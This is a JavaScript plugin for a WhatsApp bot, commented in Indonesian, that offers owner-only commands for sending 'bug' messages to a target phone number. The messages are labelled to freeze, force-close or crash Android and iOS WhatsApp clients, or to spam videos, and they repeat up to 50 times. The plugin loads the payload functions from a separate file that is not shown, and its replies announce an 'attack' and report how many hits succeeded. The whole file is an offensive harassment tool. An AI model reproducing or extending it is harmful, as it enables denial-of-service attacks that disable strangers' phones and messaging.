// cr: ported from SC_BUG_WA_VIA_TELE_V2
// Bug WA target nomor — ported ke format haimiya md
"use strict";
const path = require("path");

// ── Load func dari lib/ext/plugins/e1/bugwa/ ─────────────────────────────────
const FUNCS_DIR = path.join(__dirname, '../../haimiya/lib/ext/plugins/e1/bugwa');

let nomorFuncs = null;
function getFuncs() {
  if (!nomorFuncs) {
    nomorFuncs = require(path.join(FUNCS_DIR, "_nomor"));
  }
  return nomorFuncs;
}

// ── Daftar bug nomor ──────────────────────────────────────────────────────────
const BUG_DEFS = [
  { cmd: "layinvisible",  label: "BEBAS SPAM DELAY",       key: "LayInvisibleCombo",              rec: "5-10" },
  { cmd: "bframe",        label: "HARD DELAY X FREEZE",    key: "FrameCombo",                     rec: "5-10" },
  { cmd: "bfc",           label: "FORCE CLOSE NO CLICK",   key: "FCCombo",                        rec: "5-10" },
  { cmd: "bdelayultimate",label: "DELAY AMAN NOKOS",       key: "Delayultimate",                  rec: "5-10" },
  { cmd: "bdozer",        label: "X-BULLDOZER",            key: "BulldozerCombo",                 rec: "3-5"  },
  { cmd: "bcombo",        label: "X-COMBO",                key: "ComboAll",                       rec: "3-5"  },
  { cmd: "bspamcall",     label: "SUPER CRASH UI",         key: "SpamCallCombo",                  rec: "3-5"  },
  { cmd: "bhard",         label: "OVER BLANK & FREEZE",    key: "HardCombo",                      rec: "3-5"  },
  { cmd: "bfreeze",       label: "X-FREEZE HARD",          key: "FreezeCombo",                    rec: "3-5"  },
  { cmd: "bstuck",        label: "FREEZE CLICK STUCK",     key: "StuckCombo",                     rec: "3-5"  },
  { cmd: "bfcios",        label: "FORCE CLOSE iOS",        key: "FcIOSCombo",                     rec: "3-5"  },
  { cmd: "bcrashios",     label: "CRASH IPHONE",           key: "CrashIOSCombo",                  rec: "3-5"  },
  { cmd: "bkillios",      label: "COMBO ALL CRASH IPHONE", key: "KillIOSCombo",                   rec: "3-5"  },
  { cmd: "lockchatkx",   label: "LOCK CHAT X DESAH 💀",   key: "LockChatXDesah",                 rec: "1-3"  },
  { cmd: "bobsidiacrash", label: "OBSIDIA CRASH",          key: "ObsidiaCrash",                   rec: "3-5"  },
  { cmd: "bobsidiav2",    label: "OBSIDIA CRASH V2",       key: "ObsidiaCrashV2",                 rec: "3-5"  },
  { cmd: "bspamvideo",   label: "SPAM VIDEO",              key: "_spamVideo50",                   rec: "1"    },
  { cmd: "forcenoclick",  label: "FORCE NO CLICK",         key: "ForceNoClick",                   rec: "5-10" },
  { cmd: "bxxx",          label: "FORCLOSE INFINITY",      key: "xxx",                            rec: "1-3"  }
];

const ALL_CMDS = ["bugwa", "listbugwa", ...BUG_DEFS.map(b => b.cmd)];
const CMD_MAP  = new Map(BUG_DEFS.map(b => [b.cmd, b]));

// ── Plugin export ─────────────────────────────────────────────────────────────
module.exports = {
  name    : "bugwa-nomor",
  command : ALL_CMDS,
  category: "owner",
  desc    : "Bug WA nomor: delay, freeze, crash, combo, iOS, dll.",
  usage   : ".bugwa <nomor> <loop> <bug>\nContoh: .bugwa 6281234567890 5 bframe",
  owner   : true,
  group   : false,

  run: async (ctx) => {
    const { sock, reply, args, command, react } = ctx;
    const cmd = (command || "").toLowerCase();

    // ── .listbugwa atau .bugwa tanpa args ────────────────────────────────────
    if (cmd === "listbugwa" || (cmd === "bugwa" && !args[0])) {
      const lines = BUG_DEFS.map(
        (b, i) => `${i + 1}. \`.${b.cmd}\` — *${b.label}* _(rec: ${b.rec}x)_`
      ).join("\n");
      return reply(
        `╭─「 💥 *LIST BUG WA NOMOR* 」\n` +
        `│\n` +
        `│ Format langsung:\n` +
        `│ \`.bframe 6281234567890 5\`\n` +
        `│\n` +
        `│ Format via .bugwa:\n` +
        `│ \`.bugwa 6281234567890 5 bframe\`\n` +
        `│\n` +
        `╰──────────────────\n` +
        `\n${lines}\n\n` +
        `> _Semua bug berjalan via WA sender aktif_`
      );
    }

    // ── .bugwa <nomor> <loop> <bug> ──────────────────────────────────────────
    if (cmd === "bugwa") {
      const [nomor, loopRaw, bugCmd] = args;
      if (!nomor || !loopRaw || !bugCmd) {
        return reply(
          `❌ Format salah.\n\n` +
          `*Cara pakai:* \`.bugwa <nomor> <loop> <bug>\`\n` +
          `Contoh: \`.bugwa 6281234567890 5 bframe\`\n\n` +
          `Ketik \`.listbugwa\` untuk daftar bug.`
        );
      }
      const def = CMD_MAP.get(bugCmd.toLowerCase());
      if (!def) {
        return reply(`❌ Bug *${bugCmd}* tidak ada.\nKetik \`.listbugwa\` untuk daftar bug.`);
      }
      return execBug(sock, reply, react, def, nomor, parseInt(loopRaw) || 1);
    }

    // ── direct sub-command: .bframe 6281234567890 5 ──────────────────────────
    const def = CMD_MAP.get(cmd);
    if (!def) return;

    const [nomor, loopRaw] = args;
    if (!nomor) {
      return reply(
        `❌ Format: \`.${def.cmd} <nomor> <loop>\`\n` +
        `Contoh: \`.${def.cmd} 6281234567890 5\`\n\n` +
        `📌 *${def.label}* — rekomendasi: ${def.rec}x`
      );
    }
    return execBug(sock, reply, react, def, nomor, parseInt(loopRaw) || 1);
  }
};

// ── Executor ──────────────────────────────────────────────────────────────────
async function execBug(sock, reply, react, def, nomor, loop) {
  const rawNum = String(nomor).replace(/\D/g, "");
  if (!rawNum || rawNum.length < 7) {
    return reply(`❌ Nomor tidak valid: *${nomor}*\nContoh: 6281234567890`);
  }

  const target = `${rawNum}@s.whatsapp.net`;
  loop = Math.max(1, Math.min(loop, 50));

  const funcs  = getFuncs();
  // spamVideo butuh wrapper (50 kali)
  const fn = def.key === "_spamVideo50"
    ? (s, t) => funcs.spamVideo(s, t, 50)
    : funcs[def.key];

  if (typeof fn !== "function") {
    return reply(`❌ Fungsi *${def.key}* tidak ditemukan di _nomor.js — cek file func.`);
  }

  if (typeof react === "function") react("⚡");
  await reply(
    `💥 *${def.label}*\n\n` +
    `> Target : \`${rawNum}\`\n` +
    `> Loop   : ${loop}x\n` +
    `> Bug    : ${def.cmd}\n\n` +
    `_Memulai serangan..._`
  );

  const { sleep } = funcs;
  let ok = 0, fail = 0;
  for (let i = 0; i < loop; i++) {
    try {
      await fn(sock, target);
      ok++;
    } catch (e) {
      fail++;
      console.error(`[bugwa-nomor] ${def.cmd} loop ${i + 1}:`, e.message);
    }
    if (i < loop - 1) await sleep(1200);
  }

  if (typeof react === "function") react(fail === loop ? "❌" : "✅");
  return reply(
    `📊 *HASIL SERANGAN*\n\n` +
    `> Bug    : *${def.label}*\n` +
    `> Target : \`${rawNum}\`\n` +
    `> Berhasil: ${ok}/${loop}\n` +
    `> Gagal  : ${fail}/${loop}`
  );
}
